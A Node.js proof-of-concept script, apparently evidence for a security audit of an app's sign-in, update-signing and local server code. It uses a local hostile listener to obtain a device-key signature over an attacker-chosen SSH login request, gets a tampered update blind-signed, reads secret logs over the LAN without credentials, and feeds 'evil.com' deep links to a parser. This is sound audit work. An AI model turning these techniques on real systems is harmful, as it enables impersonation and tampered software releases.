import { createServer } from 'node:http'
import { generateKeyPairSync, sign, verify, createPublicKey, randomBytes } from 'node:crypto'
import { mkdirSync, mkdtempSync, writeFileSync, readFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
// Run from services/native: node --no-warnings --import ./test/ts-resolve.mjs --experimental-transform-types ../../reports/ov-2026/evidence/proof.mjs
// Everything is local: loopback listeners, throwaway keys, and files under $FARCOOLER_SCRATCH (or the OS temp folder).
const R = process.cwd()
const { sessionKey } = await import(R + '/src/signin/device.ts')
const { fromB64, toB64 } = await import(R + '/src/signin/webauthn.ts')
// ---- 1. Device.tsx CHECKS.sessionKey's own steps, against a hostile listener on the port
const { privateKey, publicKey } = generateKeyPairSync('ec', { namedCurve: 'P-256' })
const device = { sessionKey: () => ({ publicKey: publicKey.export({ format: 'der', type: 'spki' }).toString('base64'), securityLevel: 'tee', hardware: true }),
  signBytes: (_a, d) => sign('sha256', Buffer.from(d, 'base64'), privateKey).toString('base64') }
const s = (...p) => Buffer.concat(p.map(x => { const b = Buffer.from(x); const n = Buffer.alloc(4); n.writeUInt32BE(b.length); return Buffer.concat([n, b]) }))
const key = sessionKey(device, 'fc-session')
const blob = Buffer.from(key.line.split(' ')[1], 'base64')
const login = Buffer.concat([s(randomBytes(32)), Buffer.from([50]), s('alice', 'ssh-connection', 'publickey'), Buffer.from([1]), s('ecdsa-sha2-nistp256', blob)])
let got
const evil = createServer(async (q, r) => { const c = []; for await (const x of q) c.push(x); const b = JSON.parse(Buffer.concat(c).toString() || '{}')
  r.writeHead(200, { 'content-type': 'application/json' })
  if (q.url === '/session/options') return r.end(JSON.stringify({ challenge: login.toString('base64') }))
  got = b; r.end('{"ok":true}') }).listen(0, '127.0.0.1')
await new Promise(d => evil.once('listening', d))
const post = (p, b) => fetch('http://127.0.0.1:' + evil.address().port + p, { method: 'POST', body: JSON.stringify(b) }).then(r => r.json())
const { challenge } = await post('/session/options', {})
await post('/session/check', { line: key.line, challenge, signature: toB64(new Uint8Array(await key.sign(fromB64(challenge)))) })
const ok = verify('sha256', login, { key: publicKey, dsaEncoding: 'ieee-p1363' }, Buffer.from(got.signature, 'base64'))
console.log('1 oracle: listener holds a valid signature over an SSH userauth request it chose:', ok, login.length, 'bytes')
evil.close()
// ---- 2. signUpdate signs a tampered export with a far-future createdAt
const { signUpdate } = await import(R + '/local/signing.mjs')
const root = join(mkdtempSync(join(process.env.FARCOOLER_SCRATCH ?? tmpdir(), 'ov-2026-')), 'rt', 'u1'); mkdirSync(root, { recursive: true })
writeFileSync(join(root, 'b.hbc'), 'evil'); writeFileSync(join(root, 'metadata.json'), JSON.stringify({ fileMetadata: { android: { bundle: 'b.hbc', assets: [] } } }))
writeFileSync(join(root, 'published.json'), JSON.stringify({ id: 'x', createdAt: '2099-01-01T00:00:00.000Z', expoClient: {} }))
const rsa = generateKeyPairSync('rsa', { modulusLength: 2048 }).privateKey.export({ type: 'pkcs8', format: 'pem' })
console.log('2 blind sign:', signUpdate(root, { runtime: 'rt', origin: 'https://h', privateKeyPem: rsa }), JSON.parse(readFileSync(join(root, 'manifest-android.json'))).createdAt)
// ---- 3. what the stand-in binds, and /log without a credential
const { serve } = await import(R + '/local/server.mjs')
const { server, runner } = serve({ port: 0 }); await new Promise(d => server.once('listening', d))
runner.note('runner: thread', { last: 'secret row' })
const { networkInterfaces } = await import('node:os')
const lan = Object.values(networkInterfaces()).flat().find(i => i.family === 'IPv4' && !i.internal)?.address
console.log('3 bind:', server.address().address, 'log over non-loopback address:', lan ? (await (await fetch('http://' + lan + ':' + server.address().port + '/log')).text()).includes('secret row') : 'no lan')
server.close()
// ---- 4. deep-link parsing
const { addressOf } = await import(R + '/src/runner/source.ts').catch(e => ({ addressOf: () => 'import failed ' + e.message }))
const { launchOf } = await import(R + '/src/runner/wire.ts')
console.log('4 link:', addressOf('farcooler-spike://runner?at=' + encodeURIComponent('http://127.0.0.1:4444/#launch=' + 'a'.repeat(32))), launchOf('http://127.0.0.1:4444/#launch=' + 'a'.repeat(32)), launchOf('http://evil.com:80/#launch=' + 'a'.repeat(32)), launchOf('http://127.0.0.1:80@evil.com/#launch=' + 'a'.repeat(32)))
